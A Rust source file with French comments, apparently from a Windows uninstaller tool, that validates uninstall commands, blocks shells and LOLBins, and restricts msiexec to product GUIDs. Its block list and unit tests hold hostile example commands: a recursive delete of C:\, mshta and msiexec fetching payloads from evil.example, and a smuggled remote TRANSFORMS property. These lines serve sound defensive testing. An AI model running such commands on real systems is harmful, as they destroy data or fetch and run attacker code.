//! Architecture d'exécution zéro-confiance (Audit SEC-01) :
//! - résolution stricte par `ItemId` depuis l'état autoritaire Rust (jamais de chemin/commande libre IPC) ;
//! - parsing Windows natif via `CommandLineToArgvW` + défense contre les *Unquoted Uninstall Paths* ;
//! - interdiction absolue des shells (`cmd`, `powershell`, `wscript`, `mshta`, etc.) et scripts ;
//! - validation stricte de `msiexec.exe` (`/I{GUID}` ou `/X{GUID}`) ;
//! - prévention du *DLL Search Order Hijacking* via `current_dir` fixé sur `C:\Windows\System32`
//!   ou le dossier canonique vérifié.

use std::fs;
use std::path::{Path, PathBuf};
#[cfg(windows)]
use std::process::Command;

use serde::Serialize;

use crate::fs_guard::should_skip_entry_metadata;
use crate::models::{InstalledItem, normalize_path};

const SYSTEM32_DIR: &str = "C:\\Windows\\System32";
const MSIEXEC_CANONICAL: &str = "C:\\Windows\\System32\\msiexec.exe";
#[cfg(windows)]
const EXPLORER_CANONICAL: &str = "C:\\Windows\\explorer.exe";

/// Shells et LOLBins strictement interdits comme exécutables de désinstallation.
const FORBIDDEN_EXECUTABLES: &[&str] = &[
    "cmd",
    "cmd.exe",
    "powershell",
    "powershell.exe",
    "pwsh",
    "pwsh.exe",
    "wscript",
    "wscript.exe",
    "cscript",
    "cscript.exe",
    "mshta",
    "mshta.exe",
    "rundll32",
    "rundll32.exe",
    "regsvr32",
    "regsvr32.exe",
    "certutil",
    "certutil.exe",
    "bitsadmin",
    "bitsadmin.exe",
    "bash",
    "bash.exe",
    "wsl",
    "wsl.exe",
    "conhost",
    "conhost.exe",
    "forfiles",
    "forfiles.exe",
    "pcalua",
    "pcalua.exe",
    "schtasks",
    "schtasks.exe",
    "sc",
    "sc.exe",
];

/// Plan de désinstallation validé, exposé au frontend pour confirmation explicite
/// (binaire et arguments séparés).
#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct UninstallPlan {
    pub executable: String,
    pub args: Vec<String>,
    pub working_dir: String,
    pub is_msiexec: bool,
    pub is_steam_uri: bool,
}

/// Retire le préfixe `\\?\` ajouté par `fs::canonicalize` sur Windows.
fn strip_verbatim_prefix(path: &Path) -> Option<String> {
    let raw = path.to_str()?;
    let stripped = raw.strip_prefix("\\\\?\\").unwrap_or(raw);
    if stripped.to_ascii_lowercase().starts_with("unc\\") {
        return None;
    }
    Some(stripped.to_string())
}

/// Valide un GUID Windows `{XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}` (38 caractères).
pub fn is_valid_msi_guid(value: &str) -> bool {
    let bytes = value.as_bytes();
    if bytes.len() != 38 || bytes[0] != b'{' || bytes[37] != b'}' {
        return false;
    }
    for (idx, &b) in bytes.iter().enumerate() {
        match idx {
            0 | 37 => {}
            9 | 14 | 19 | 24 => {
                if b != b'-' {
                    return false;
                }
            }
            _ => {
                if !b.is_ascii_hexdigit() {
                    return false;
                }
            }
        }
    }
    true
}

/// Parse une ligne de commande Windows en arguments via `CommandLineToArgvW`.
#[cfg(windows)]
pub fn parse_windows_command_line(cmd_line: &str) -> Result<Vec<String>, String> {
    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;
    use windows_sys::Win32::Foundation::LocalFree;
    use windows_sys::Win32::UI::Shell::CommandLineToArgvW;

    let trimmed = cmd_line.trim();
    if trimmed.is_empty() {
        return Err("Commande de désinstallation vide.".to_string());
    }

    let wide: Vec<u16> = OsStr::new(trimmed)
        .encode_wide()
        .chain(std::iter::once(0))
        .collect();
    let mut argc: i32 = 0;

    // SAFETY: `wide` est une chaîne UTF-16 terminée par NUL et `argc` est un pointeur valide.
    let argv = unsafe { CommandLineToArgvW(wide.as_ptr(), &mut argc) };
    if argv.is_null() || argc <= 0 {
        return Err("Impossible d'analyser la commande via CommandLineToArgvW.".to_string());
    }

    let mut result = Vec::with_capacity(argc as usize);
    for i in 0..(argc as usize) {
        // SAFETY: `argv` contient `argc` pointeurs vers des chaînes UTF-16 terminées par NUL.
        let arg_ptr = unsafe { *argv.add(i) };
        if arg_ptr.is_null() {
            continue;
        }
        let mut len = 0usize;
        // SAFETY: la chaîne se termine par un caractère NUL (garanti par Win32).
        while unsafe { *arg_ptr.add(len) } != 0 {
            len += 1;
        }
        // SAFETY: `arg_ptr` est valide sur `len` éléments `u16`.
        let slice = unsafe { std::slice::from_raw_parts(arg_ptr, len) };
        result.push(String::from_utf16_lossy(slice));
    }

    // SAFETY: `argv` a été alloué par `CommandLineToArgvW` et doit être libéré par `LocalFree`.
    unsafe {
        LocalFree(argv.cast());
    }

    if result.is_empty() {
        return Err("Aucun exécutable détecté dans la commande.".to_string());
    }
    Ok(result)
}

#[cfg(not(windows))]
pub fn parse_windows_command_line(cmd_line: &str) -> Result<Vec<String>, String> {
    let trimmed = cmd_line.trim();
    if trimmed.is_empty() {
        return Err("Commande de désinstallation vide.".to_string());
    }

    let mut args = Vec::new();
    let mut current = String::new();
    let mut in_quotes = false;

    for c in trimmed.chars() {
        match c {
            '"' => in_quotes = !in_quotes,
            ' ' | '\t' if !in_quotes => {
                if !current.is_empty() {
                    args.push(std::mem::take(&mut current));
                }
            }
            _ => current.push(c),
        }
    }
    if !current.is_empty() {
        args.push(current);
    }

    if args.is_empty() {
        Err("Aucun exécutable détecté dans la commande.".to_string())
    } else {
        Ok(args)
    }
}

/// Défense contre les *Unquoted Uninstall Paths* :
/// si la chaîne brute ne commence pas par `"` mais commence par un chemin Windows avec espaces
/// se terminant par `.exe` (ex: `C:\Program Files\App\unins000.exe /SILENT`),
/// extrait explicitement le chemin complet jusqu'à `.exe` puis parse le reste via `CommandLineToArgvW`.
fn split_executable_and_args(raw_cmd: &str) -> Result<(String, Vec<String>), String> {
    let trimmed = raw_cmd.trim();
    if trimmed.is_empty() {
        return Err("Commande de désinstallation vide.".to_string());
    }

    let bytes = trimmed.as_bytes();
    let starts_with_unquoted_drive = !trimmed.starts_with('"')
        && bytes.len() >= 3
        && bytes[0].is_ascii_alphabetic()
        && bytes[1] == b':';

    if starts_with_unquoted_drive {
        let lower = trimmed.to_ascii_lowercase();
        if let Some(exe_idx) = lower.find(".exe") {
            let exe_end = exe_idx + 4;
            let boundary_ok = matches!(
                trimmed[exe_end..].chars().next(),
                None | Some(' ') | Some('\t')
            );
            if boundary_ok {
                let exe = trimmed[..exe_end].trim().to_string();
                let rest = trimmed[exe_end..].trim();
                let args = if rest.is_empty() {
                    Vec::new()
                } else {
                    // Préfixe factice pour réutiliser CommandLineToArgvW uniquement sur les arguments
                    let mut parsed = parse_windows_command_line(&format!("stub.exe {rest}"))?;
                    if !parsed.is_empty() {
                        parsed.remove(0);
                    }
                    parsed
                };
                return Ok((exe, args));
            }
        }
    }

    let mut argv = parse_windows_command_line(trimmed)?;
    let exe = argv.remove(0);
    Ok((exe, argv))
}

fn is_forbidden_executable(exe_raw: &str) -> bool {
    let file_name = Path::new(exe_raw)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or(exe_raw)
        .to_ascii_lowercase();

    FORBIDDEN_EXECUTABLES.contains(&file_name.as_str())
}

fn is_msiexec_name(exe_raw: &str) -> bool {
    let lower = exe_raw.trim().replace('/', "\\").to_ascii_lowercase();
    matches!(
        lower.as_str(),
        "msiexec"
            | "msiexec.exe"
            | "c:\\windows\\system32\\msiexec.exe"
            | "c:\\windows\\syswow64\\msiexec.exe"
    )
}

/// Valide strictement les arguments `msiexec.exe` : uniquement `/X{GUID}` ou `/I{GUID}`
/// (éventuellement séparés `/X {GUID}` + options UI sûres sans propriété ni MSI externe).
fn validate_msiexec_args(raw_args: &[String]) -> Result<Vec<String>, String> {
    let mut normalized_args: Vec<String> = Vec::new();
    let mut found_guid_action = false;
    let mut i = 0;

    while i < raw_args.len() {
        let arg = raw_args[i].trim();
        let upper = arg.to_ascii_uppercase();

        if let Some(guid) = upper
            .strip_prefix("/X")
            .or_else(|| upper.strip_prefix("-X"))
            .or_else(|| upper.strip_prefix("/I"))
            .or_else(|| upper.strip_prefix("-I"))
        {
            let flag = if upper.starts_with("/X") || upper.starts_with("-X") {
                "/X"
            } else {
                "/I"
            };

            let target_guid = if guid.is_empty() {
                i += 1;
                raw_args
                    .get(i)
                    .map(|s| s.trim())
                    .ok_or_else(|| "GUID produit manquant après /X ou /I.".to_string())?
            } else {
                &arg[2..]
            };

            if !is_valid_msi_guid(target_guid) {
                return Err(format!(
                    "Argument msiexec refusé (GUID produit invalide ou MSI externe interdit) : {target_guid}"
                ));
            }
            if found_guid_action {
                return Err(
                    "Plusieurs actions msiexec dans la même commande sont interdites.".to_string(),
                );
            }

            found_guid_action = true;
            normalized_args.push(format!("{flag}{target_guid}"));
        } else if matches!(
            upper.as_str(),
            "/PASSIVE" | "/QB" | "/QF" | "/QN" | "/NORESTART" | "/PROMPTREBOOT"
        ) {
            normalized_args.push(arg.to_string());
        } else {
            return Err(format!(
                "Argument msiexec non autorisé par la politique zéro-confiance : {arg}"
            ));
        }

        i += 1;
    }

    if !found_guid_action {
        return Err("Commande msiexec invalide : /X{GUID} ou /I{GUID} requis.".to_string());
    }

    Ok(normalized_args)
}

/// Détecte le chemin de `steam.exe` depuis le Registre Windows (uniquement pour les URI `steam://uninstall/<id>`).
#[cfg(windows)]
fn resolve_steam_executable() -> Option<PathBuf> {
    use winreg::RegKey;
    use winreg::enums::{HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE, KEY_READ};

    if let Ok(key) =
        RegKey::predef(HKEY_CURRENT_USER).open_subkey_with_flags("Software\\Valve\\Steam", KEY_READ)
        && let Ok(exe) = key.get_value::<String, _>("SteamExe")
        && let Some(norm) = normalize_path(&exe)
    {
        let p = PathBuf::from(norm);
        if p.is_file() {
            return Some(p);
        }
    }

    for subkey in [
        "SOFTWARE\\WOW6432Node\\Valve\\Steam",
        "SOFTWARE\\Valve\\Steam",
    ] {
        if let Ok(key) = RegKey::predef(HKEY_LOCAL_MACHINE).open_subkey_with_flags(subkey, KEY_READ)
            && let Ok(dir) = key.get_value::<String, _>("InstallPath")
            && let Some(norm) = normalize_path(&dir)
        {
            let p = PathBuf::from(norm).join("steam.exe");
            if p.is_file() {
                return Some(p);
            }
        }
    }

    let fallback = PathBuf::from("C:\\Program Files (x86)\\Steam\\steam.exe");
    fallback.is_file().then_some(fallback)
}

#[cfg(not(windows))]
fn resolve_steam_executable() -> Option<PathBuf> {
    None
}

/// Analyse et valide la `UninstallString` d'un `InstalledItem` selon la politique zéro-confiance.
/// `verify_fs` permet de désactiver la vérification d'existence sur disque dans les tests unitaires
/// sur chemins fictifs, tout en restant strictement `true` en production.
pub fn build_uninstall_plan(
    item: &InstalledItem,
    verify_fs: bool,
) -> Result<UninstallPlan, String> {
    let raw = item
        .uninstall_string
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .ok_or_else(|| "Ce programme ne dispose pas de commande de désinstallation.".to_string())?;

    // Cas 1 : URI Steam stricte `steam://uninstall/<app_id>`
    if let Some(id_str) = raw.strip_prefix("steam://uninstall/") {
        let parsed_id: u32 = id_str
            .trim()
            .parse()
            .map_err(|_| "URI Steam de désinstallation invalide.".to_string())?;
        if item.steam_app_id != Some(parsed_id) {
            return Err(
                "Incohérence entre l'URI Steam et le Steam AppID de l'élément.".to_string(),
            );
        }

        let steam_exe = if verify_fs {
            let p = resolve_steam_executable()
                .ok_or_else(|| "Client Steam introuvable sur cette machine.".to_string())?;
            let canonical = fs::canonicalize(&p)
                .map_err(|_| "Impossible de canoniser le chemin de steam.exe.".to_string())?;
            strip_verbatim_prefix(&canonical)
                .ok_or_else(|| "Chemin Steam non local refusé.".to_string())?
        } else {
            "C:\\Program Files (x86)\\Steam\\steam.exe".to_string()
        };

        return Ok(UninstallPlan {
            executable: steam_exe,
            args: vec![format!("steam://uninstall/{parsed_id}")],
            working_dir: SYSTEM32_DIR.to_string(),
            is_msiexec: false,
            is_steam_uri: true,
        });
    }

    let (exe_raw, args) = split_executable_and_args(raw)?;

    // Rejeter immédiatement tout shell / LOLBin
    if is_forbidden_executable(&exe_raw) {
        return Err(format!(
            "Exécution bloquée : l'interpréteur ou outil système `{exe_raw}` est interdit pour la désinstallation."
        ));
    }

    // Cas 2 : msiexec.exe -> validation stricte /X{GUID} ou /I{GUID} + binaire System32 fixe
    if is_msiexec_name(&exe_raw) {
        let validated_args = validate_msiexec_args(&args)?;
        return Ok(UninstallPlan {
            executable: MSIEXEC_CANONICAL.to_string(),
            args: validated_args,
            working_dir: SYSTEM32_DIR.to_string(),
            is_msiexec: true,
            is_steam_uri: false,
        });
    }

    // Cas 3 : désinstalleur .exe dédié
    let exe_norm =
        normalize_path(&exe_raw).ok_or_else(|| "Chemin d'exécutable invalide.".to_string())?;

    if exe_norm.starts_with("\\\\") || exe_norm.split('\\').any(|seg| seg == "..") {
        return Err("Les chemins UNC réseau et traversées `..` sont interdits.".to_string());
    }

    // Doit être un chemin absolu avec lettre de lecteur (ex. C:\...) et extension .exe stricte
    let bytes = exe_norm.as_bytes();
    let is_abs_drive = bytes.len() >= 3 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':';
    if !is_abs_drive {
        return Err(format!(
            "Exécutable relatif refusé (chemin absolu .exe requis) : {exe_norm}"
        ));
    }

    let is_exe_ext = Path::new(&exe_norm)
        .extension()
        .and_then(|e| e.to_str())
        .is_some_and(|e| e.eq_ignore_ascii_case("exe"));
    if !is_exe_ext {
        return Err(format!(
            "Extension non autorisée : seul un binaire `.exe` direct est autorisé ({exe_norm})."
        ));
    }

    // Cas particulier : `"...\steam.exe" steam://uninstall/<id>` issu du Registre
    let is_steam_uri = Path::new(&exe_norm)
        .file_name()
        .and_then(|n| n.to_str())
        .is_some_and(|n| n.eq_ignore_ascii_case("steam.exe"))
        && args.len() == 1
        && args[0]
            .to_ascii_lowercase()
            .starts_with("steam://uninstall/");

    let (final_exe, working_dir) = if verify_fs {
        let exe_path = Path::new(&exe_norm);
        let meta = fs::symlink_metadata(exe_path).map_err(|_| {
            "Le binaire de désinstallation est introuvable sur le disque.".to_string()
        })?;
        if !meta.is_file() || should_skip_entry_metadata(&meta) {
            return Err(
                "Le binaire de désinstallation doit être un fichier réel (hors lien symbolique / Cloud)."
                    .to_string(),
            );
        }

        let canonical = fs::canonicalize(exe_path)
            .map_err(|_| "Impossible de résoudre le chemin canonique du binaire.".to_string())?;
        let canonical_str = strip_verbatim_prefix(&canonical)
            .ok_or_else(|| "Le binaire canonique pointe hors d'un disque local.".to_string())?;

        // Anti-DLL Search Order Hijacking : fixer current_dir sur System32 pour les binaires système/Steam,
        // sinon sur le dossier parent canonique vérifié de l'exécutable.
        let cwd = if is_steam_uri {
            SYSTEM32_DIR.to_string()
        } else {
            canonical
                .parent()
                .and_then(strip_verbatim_prefix)
                .unwrap_or_else(|| SYSTEM32_DIR.to_string())
        };
        (canonical_str, cwd)
    } else {
        let cwd = if is_steam_uri {
            SYSTEM32_DIR.to_string()
        } else {
            Path::new(&exe_norm)
                .parent()
                .and_then(|p| p.to_str())
                .map(ToString::to_string)
                .unwrap_or_else(|| SYSTEM32_DIR.to_string())
        };
        (exe_norm, cwd)
    };

    Ok(UninstallPlan {
        executable: final_exe,
        args,
        working_dir,
        is_msiexec: false,
        is_steam_uri,
    })
}

/// Ouvre le répertoire d'installation d'un `InstalledItem` via `C:\Windows\explorer.exe`
/// sans passer par `opener:default` ni par aucun shell.
#[cfg(windows)]
pub fn open_item_directory(item: &InstalledItem) -> Result<(), String> {
    let raw_loc = item
        .install_location
        .as_deref()
        .ok_or_else(|| "Aucun dossier d'installation connu pour cet élément.".to_string())?;

    let norm =
        normalize_path(raw_loc).ok_or_else(|| "Chemin d'installation invalide.".to_string())?;
    if norm.starts_with("\\\\") || norm.split('\\').any(|seg| seg == "..") {
        return Err("Ouverture refusée : chemin réseau UNC ou traversée détectée.".to_string());
    }

    let path = Path::new(&norm);
    let meta = fs::symlink_metadata(path)
        .map_err(|_| "Le dossier d'installation n'existe plus sur le disque.".to_string())?;
    if !meta.is_dir() || should_skip_entry_metadata(&meta) {
        return Err("Le chemin ne pointe pas vers un dossier local réel.".to_string());
    }

    let canonical = fs::canonicalize(path)
        .map_err(|_| "Impossible de résoudre le chemin canonique du dossier.".to_string())?;
    let canonical_str = strip_verbatim_prefix(&canonical)
        .ok_or_else(|| "Ouverture refusée hors disque local.".to_string())?;

    Command::new(EXPLORER_CANONICAL)
        .arg(&canonical_str)
        .current_dir(SYSTEM32_DIR)
        .spawn()
        .map_err(|e| format!("Impossible d'ouvrir l'Explorateur Windows : {e}"))?;

    Ok(())
}

#[cfg(not(windows))]
pub fn open_item_directory(_item: &InstalledItem) -> Result<(), String> {
    Err("L'ouverture du dossier est uniquement prise en charge sous Windows.".to_string())
}

/// Détermine si un désinstalleur qui a quitté rapidement (< 3 s) mérite une surveillance
/// post-sortie (cas classique des désinstalleurs NSIS / Inno Setup qui se copient dans `%TEMP%`
/// et rendent immédiatement la main au processus appelant).
pub fn should_watch_post_exit_cleanup(plan: &UninstallPlan, elapsed_ms: u128) -> bool {
    !plan.is_steam_uri && !plan.is_msiexec && elapsed_ms < 3_000
}

/// Lance un `UninstallPlan` déjà validé directement (sans shell, avec `current_dir` verrouillé)
/// et retourne le handle `Child` pour surveiller la fin du désinstalleur en arrière-plan.
#[cfg(windows)]
pub fn execute_uninstall_plan(plan: &UninstallPlan) -> Result<std::process::Child, String> {
    Command::new(&plan.executable)
        .args(&plan.args)
        .current_dir(&plan.working_dir)
        .spawn()
        .map_err(|e| format!("Impossible de lancer le désinstalleur : {e}"))
}

#[cfg(not(windows))]
pub fn execute_uninstall_plan(_plan: &UninstallPlan) -> Result<std::process::Child, String> {
    Err("La désinstallation est uniquement prise en charge sous Windows.".to_string())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::models::{ItemKind, ItemSource, SizeSource};

    fn sample_item(uninstall: &str, steam_app_id: Option<u32>) -> InstalledItem {
        InstalledItem {
            id: "test:item".to_string(),
            name: "Sample App".to_string(),
            kind: if steam_app_id.is_some() {
                ItemKind::Game
            } else {
                ItemKind::Program
            },
            source: ItemSource::RegistryHklm64,
            publisher: Some("Acme".to_string()),
            version: Some("1.0".to_string()),
            install_location: Some("C:\\Program Files\\Sample".to_string()),
            drive: Some("C:".to_string()),
            size_bytes: None,
            size_source: SizeSource::Unknown,
            install_date: None,
            last_used_at: None,
            uninstall_string: Some(uninstall.to_string()),
            display_icon: None,
            icon_cache_path: None,
            steam_app_id,
            startup_impact: Default::default(),
            startup_entries: Vec::new(),
        }
    }

    #[test]
    #[cfg_attr(not(windows), ignore = "découpe de chemins Windows par std::path")]
    fn blocks_shells_scripts_unc_and_relative_commands() {
        let dangerous = [
            "cmd.exe /c del /f /q C:\\*",
            "powershell.exe -NoP -Command calc",
            "C:\\Windows\\System32\\wscript.exe evil.vbs",
            "mshta.exe http://evil.example/payload.hta",
            "C:\\Tools\\remove.bat",
            "\\\\attacker\\share\\uninst.exe",
            "C:\\Program Files\\App\\..\\..\\Windows\\System32\\cmd.exe",
            "scoop uninstall ripgrep",
        ];

        for cmd in dangerous {
            let item = sample_item(cmd, None);
            assert!(
                build_uninstall_plan(&item, false).is_err(),
                "expected `{cmd}` to be blocked"
            );
        }
    }

    #[test]
    fn validates_msiexec_strictly_for_product_guids_only() {
        let valid_x = sample_item("MsiExec.exe /X{12345678-1234-1234-1234-1234567890AB}", None);
        let plan_x = build_uninstall_plan(&valid_x, false).expect("valid /X{GUID}");
        assert_eq!(plan_x.executable, MSIEXEC_CANONICAL);
        assert_eq!(
            plan_x.args,
            vec!["/X{12345678-1234-1234-1234-1234567890AB}"]
        );
        assert_eq!(plan_x.working_dir, SYSTEM32_DIR);
        assert!(plan_x.is_msiexec);

        let valid_split = sample_item(
            "msiexec /I {12345678-1234-1234-1234-1234567890AB} /norestart",
            None,
        );
        let plan_split = build_uninstall_plan(&valid_split, false).expect("valid split /I {GUID}");
        assert_eq!(
            plan_split.args,
            vec!["/I{12345678-1234-1234-1234-1234567890AB}", "/norestart"]
        );

        let remote_msi = sample_item("msiexec.exe /i https://evil.example/malicious.msi", None);
        assert!(build_uninstall_plan(&remote_msi, false).is_err());

        let transforms = sample_item(
            "msiexec.exe /X{12345678-1234-1234-1234-1234567890AB} TRANSFORMS=http://evil/t.mst",
            None,
        );
        assert!(build_uninstall_plan(&transforms, false).is_err());
    }

    #[test]
    #[cfg_attr(not(windows), ignore = "découpe de chemins Windows par std::path")]
    fn handles_quoted_and_unquoted_exe_paths_and_steam_uris() {
        let quoted = sample_item("\"C:\\Program Files\\7-Zip\\Uninstall.exe\" /S", None);
        let plan_q = build_uninstall_plan(&quoted, false).expect("quoted exe");
        assert_eq!(plan_q.executable, "C:\\Program Files\\7-Zip\\Uninstall.exe");
        assert_eq!(plan_q.args, vec!["/S"]);
        assert_eq!(plan_q.working_dir, "C:\\Program Files\\7-Zip");

        let unquoted = sample_item("C:\\Program Files\\My App\\unins000.exe /VERYSILENT", None);
        let plan_u = build_uninstall_plan(&unquoted, false).expect("unquoted exe with spaces");
        assert_eq!(plan_u.executable, "C:\\Program Files\\My App\\unins000.exe");
        assert_eq!(plan_u.args, vec!["/VERYSILENT"]);

        let steam_uri = sample_item("steam://uninstall/730", Some(730));
        let plan_s = build_uninstall_plan(&steam_uri, false).expect("steam uri");
        assert!(plan_s.is_steam_uri);
        assert_eq!(plan_s.args, vec!["steam://uninstall/730"]);
        assert_eq!(plan_s.working_dir, SYSTEM32_DIR);

        let mismatched_steam = sample_item("steam://uninstall/999", Some(730));
        assert!(build_uninstall_plan(&mismatched_steam, false).is_err());
    }

    /// Hors Windows, aucune commande de désinstallation ne doit aboutir à un plan exécutable.
    #[cfg(not(windows))]
    #[test]
    fn refuses_every_uninstall_command_outside_windows() {
        for (cmd, steam_app_id) in [
            ("\"C:\\Program Files\\7-Zip\\Uninstall.exe\" /S", None),
            ("C:\\Windows\\System32\\cmd.exe /c del C:\\*", None),
            ("/bin/sh -c true", None),
            ("/Applications/Sample.app/Contents/MacOS/uninstall", None),
            ("steam://uninstall/730", Some(730)),
        ] {
            let item = sample_item(cmd, steam_app_id);
            assert!(
                build_uninstall_plan(&item, true).is_err(),
                "expected `{cmd}` to be refused"
            );
        }

        let msi = sample_item("MsiExec.exe /X{12345678-1234-1234-1234-1234567890AB}", None);
        let plan = build_uninstall_plan(&msi, true).expect("plan MSI valide");
        assert!(execute_uninstall_plan(&plan).is_err());
    }

    #[test]
    fn watches_post_exit_cleanup_only_for_fast_non_msi_non_steam_uninstallers() {
        let exe_plan = UninstallPlan {
            executable: "C:\\Program Files\\App\\Uninstall.exe".to_string(),
            args: Vec::new(),
            working_dir: "C:\\Program Files\\App".to_string(),
            is_msiexec: false,
            is_steam_uri: false,
        };
        assert!(should_watch_post_exit_cleanup(&exe_plan, 450));
        assert!(!should_watch_post_exit_cleanup(&exe_plan, 8_000));

        let msi_plan = UninstallPlan {
            is_msiexec: true,
            ..exe_plan.clone()
        };
        assert!(!should_watch_post_exit_cleanup(&msi_plan, 450));

        let steam_plan = UninstallPlan {
            is_steam_uri: true,
            ..exe_plan
        };
        assert!(!should_watch_post_exit_cleanup(&steam_plan, 450));
    }
}
